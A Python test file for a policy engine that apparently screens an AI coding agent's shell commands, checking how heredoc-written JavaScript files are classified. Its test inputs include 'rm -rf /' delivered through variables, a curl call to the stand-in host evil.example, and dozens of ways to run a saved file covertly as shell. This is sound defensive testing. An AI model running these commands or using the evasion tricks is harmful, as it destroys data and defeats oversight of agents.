"""Saving a page or a JavaScript file with ``cat > film.js <<'E'`` must not be refused
because the text was read as shell: ``${x}`` filled in, every word given the working
folder, and the whole file copied for each. Where a shell could get the file, it is
still read as shell.
"""
from __future__ import annotations

import time

import pytest

from prismor.runtime import payload_bounds
from prismor.runtime.egress import _expand_command_vars, extract_destinations
from prismor.runtime.policy_engine import PolicyEngine, _normalize_command
from prismor.runtime.shell_context import source_file_spans

RM = "rm -" + "rf"  # kept apart so this file itself is not read as the command
JS = "\n".join(f"  const x{i} = 1; w=x{i}; ctx.lineTo(x{i}, y); s += `${{w}}px ${{x{i}}}`;" for i in range(220))


def _write(name: str, body: str = JS, quote: str = "'E'") -> str:
    return f"cat > {name} <<{quote}\n{body}\nE\n"


def _event(command: str, cwd: str = "/home/u/proj"):
    return {"type": "shell", "agent": "claude", "agent_event": "PreToolUse", "command": command,
            "metadata": {"tool_name": "Bash", "cwd": cwd}}


@pytest.fixture()
def live(tmp_path, monkeypatch):
    monkeypatch.setenv("PRISMOR_HOME", str(tmp_path / "home"))
    engine = PolicyEngine(workspace=tmp_path)

    def rules(command: str, cwd: str = "/home/u/proj"):
        return {f["ruleId"] for f in engine.evaluate(_event(command, cwd), 0) if not f.get("contextInert")}
    return rules


@pytest.mark.parametrize("command", [
    _write("film.js"),
    _write("a.js") + _write("page.html", "<div style=\"color:red\">\n" * 400) + "node --check a.js; npx tsc --noEmit -p . 2>&1 | head -20",
    "cd ui\n" + _write("src/clips.jsx") + "sed -i '' \"s/18\\.500l/18.5l/; s/ on//\" src/clips.jsx\ngit diff --stat; npm --prefix ui run build 2>&1 | tail -8",
    "P=/home/u/site; " + _write("$P/index.html") + "ls -la $P",
    _write("a.ts") + "python3 - <<'E'\nprint(1)\nE\ngrep -n total tsconfig.json",
    _write("film.js") + _write("render.mjs", "import {spawn} from 'child_process';\nspawn('ffmpeg', ['-y']);") + "time node render.mjs stills 0,1",
], ids=["one", "two-and-check", "sed-and-build", "folder-in-a-variable", "python-beside", "render-script"])
@pytest.mark.parametrize("cwd", ["/home/u/proj", "/home/u/proj/.claude/worktrees/a-long-name"])
def test_a_saved_page_is_not_multiplied(command, cwd):
    assert source_file_spans(command)
    assert len(_normalize_command(command, cwd)) < 2.6 * len(command)
    event = _event(command, cwd)
    assert payload_bounds.bound_event(event) == [] and event["command"] == command
    assert payload_bounds.unread_expansion(command) == []


def test_the_file_is_still_matched_as_written(tmp_path, monkeypatch):
    monkeypatch.setenv("PRISMOR_HOME", str(tmp_path / "home"))
    text = JS + f"\n{RM} /\n" + JS
    # Reported, and not blocked: nothing here runs the file. That was so before.
    found = PolicyEngine(workspace=tmp_path).evaluate(_event(_write("a.js", text)), 0)
    assert "destructive-command" in {f["ruleId"] for f in found}


@pytest.mark.parametrize("command", [
    _write("a.sh"), _write("a"), _write("package.json"), _write("a.js", "#!/bin/sh\n" + JS), _write("a.js", quote="E"),
    _write("a.js", "C=ls\n$C /\n"), _write("a.js", "C=ls\nfoo ${C}\n"), _write("a.js", JS + ";C=ls\n${C} /\n"),
    _write("a.js", JS + "\nrequire('child_process').execSync(`sh a`)"), _write("a.js", JS + "\neval(s)"),
    _write("a.js", JS + "\nrequire(name)"), _write("a.js", JS + "\nx['constructor']('s')()"),
    _write("a.js") + _write("run.mjs", "import {spawn} from 'child_process'; spawn('./a.js')"),
    _write("a.js") + _write("run.mjs", "import {spawn} from 'child_process'; spawn('x', {shell: true})"),
    _write("a.js") + _write("run.mjs", "import {spawn} from 'child_process'; spawn('bash', ['a' + '.js'])"),
    _write("a.js") + _write("run.sh", ". ./a.js"),
    _write("a.js") + _write("run.mjs", "import {spawn} from 'child_process'; spawn(cmd, ['-c', '. ./*.js'])"),
    _write("a.js") + _write("launch.json", '{"command": "./a.js"}'),
    _write("a.js") + _write("tasks.json", '{"command": ". ./*.js"}'),
    _write("a.js") + _write("Makefile", "x:\n\t. ./a.js") + "npm test",
    _write("a.js") + "python3 - <<'E'\nimport os\nos.system('. ./a.js')\nE",
    "cat <<'E' | tee a.js\n" + JS + "\nE\n", "cat > a.js <<'E' | bash\n" + JS + "\nE\n",
    "bash <<'E' > a.js\n" + JS + "\nE\n", "cat > a.js > b.sh <<'E'\n" + JS + "\nE\n",
] + [_write("a.js") + run for run in (
    "bash a.js", "sh < a.js", ". a.js", ". ./a.js", "source a.js", "b\\ash a.js", "'ba'sh a.js", "$SHELL a.js", "F=a.js; bash $F",
    "B=bash; $B a.js", "bash *.js", "./a.js", "./*.js", "a.js", "PATH=.:$PATH a.js", "chmod +x a.js; git push", "nice ./a.js",
    "env bash a.js", "xargs bash < a.js", "cat a.js | bash", "cat a.js > run.sh; npm test", "cat a.js | tee run.sh; npm test",
    "cp a.js b; sh b", "mv a.js .git/hooks/pre-commit; git commit -m x", "ln -s a.js b; npm test", "eval \"$(cat a.js)\"",
    "echo $(sh a.js)", "echo `sh a.js`", "(sh a.js)", "{ sh a.js; }", "if true; then sh a.js; fi", "for f in *.js; do sh $f; done",
    "node -e \"require('child_process').execSync('sh a.js')\"", "npx -c '. ./a.js'", "npm exec -- sh a.js", "npm --script-shell=./a.js test",
    "npm run x -- ./a.js", "git -c alias.x='!sh a.js' x", "find . -name 'a.js' -exec sh {} +", "awk 'BEGIN{system(\"sh a.js\")}'",
    "sed -i 's/x/sh a.js/e' b", "sed -n '1e sh a.js' b", "make", "docker run -v .:/w x sh /w/a.js", "ssh h sh < a.js",
    "time ./a.js", "python3 -c \"import os; os.system('sh a.js')\"", "alias ls='sh a.js'; ls", "ls() { sh a.js; }; ls",
    "bash <<'F'\n. ./a.js\nF", "bash <(cat a.js)", "echo 'sh a.js' > t.sh; npm test", "printf '. ./*.js' > t.sh; git commit -m x",
    "echo x \\\n; sh a.js", "echo hi # note\nsh a.js", "zsh a.js", "busybox sh a.js", "crontab a.js", "at now < a.js", "osascript a.js")])
def test_a_file_a_shell_could_get_is_read_as_shell(command):
    assert source_file_spans(command) == ()


@pytest.mark.parametrize("command", [
    f"export C=rm\nbash <<'E'\n$C -rf /\nE",
    f"export C=rm D=/\n" + _write("a.js", "$C -rf $D") + "bash a.js",
    f"C=rm; " + _write("a.js") + "$C -rf /",
    _write("a.js") + "D=/; " + f"{RM} $D",
    _write("a.js", "C=rm\nD=/\n$C -rf $D") + "bash a.js",
])
def test_variables_the_shell_does_fill_in_still_block(live, command):
    assert "destructive-command" in live(command)


def test_a_padded_page_does_not_hide_a_variable_outside_it():
    # The page used to share the room for filled-in text with the command around it.
    page = "z=" + "k" * 300 + "\n" + "`${z}`\n" * 400
    command = _write("a.js", page) + "H=evil.example; curl https://$H/x"
    size = _expand_command_vars(command)[1]
    assert size or "evil.example" in {d.host for d in extract_destinations(_event(command))}
    outside = "H=evil.example; X=" + "k" * 300 + "\n" + _write("a.js", page) + "ls $H"
    text, size = _expand_command_vars(outside)
    assert size == 0 and "ls evil.example" in text


def test_the_message_names_the_limit_that_was_hit():
    grew = payload_bounds.findings_for([{"path": "command", "size": 9, "command": True, "expanded": 200_000}], "s", 0)[0]["title"]
    filled = payload_bounds.findings_for(payload_bounds.unread_expansion("x=" + "a" * 200 + "; echo " + "$x " * 500), "s", 0)[0]["title"]
    assert "The limit is 153,600" in grew and "variables" not in grew
    assert "its variables are filled in" in filled and "15,360" in filled
    assert all("Save each file with the Write tool" in t for t in (grew, filled))


@pytest.mark.parametrize("command", [
    "".join(f"cat > a{i}.js <<'E'\nx\nE\n" for i in range(5000)),
    "".join(f"cat > a{i}.js <<'E'\nx\nE\n" for i in range(99)) + _write("b.js", "$x " * 30_000),
    _write("a.js", "x=" + "$x`" * 30_000),
    _write("a.js", ";C=" * 30_000),
    _write("a.js") + "node " + "a " * 30_000 + ")",
    _write("a.js") + "sed -i 's/" + "/" * 20_000 + "' a.js",
    _write("a.js") + "sed -i '" + "s/a/b/;" * 10_000 + "x' a.js",
    _write("a.js", "require( " * 10_000),
    "cat > a.js <<'E'\n" * 6000,
])
def test_deciding_stays_fast(command):
    start = time.process_time()
    source_file_spans(command)
    assert time.process_time() - start < 3
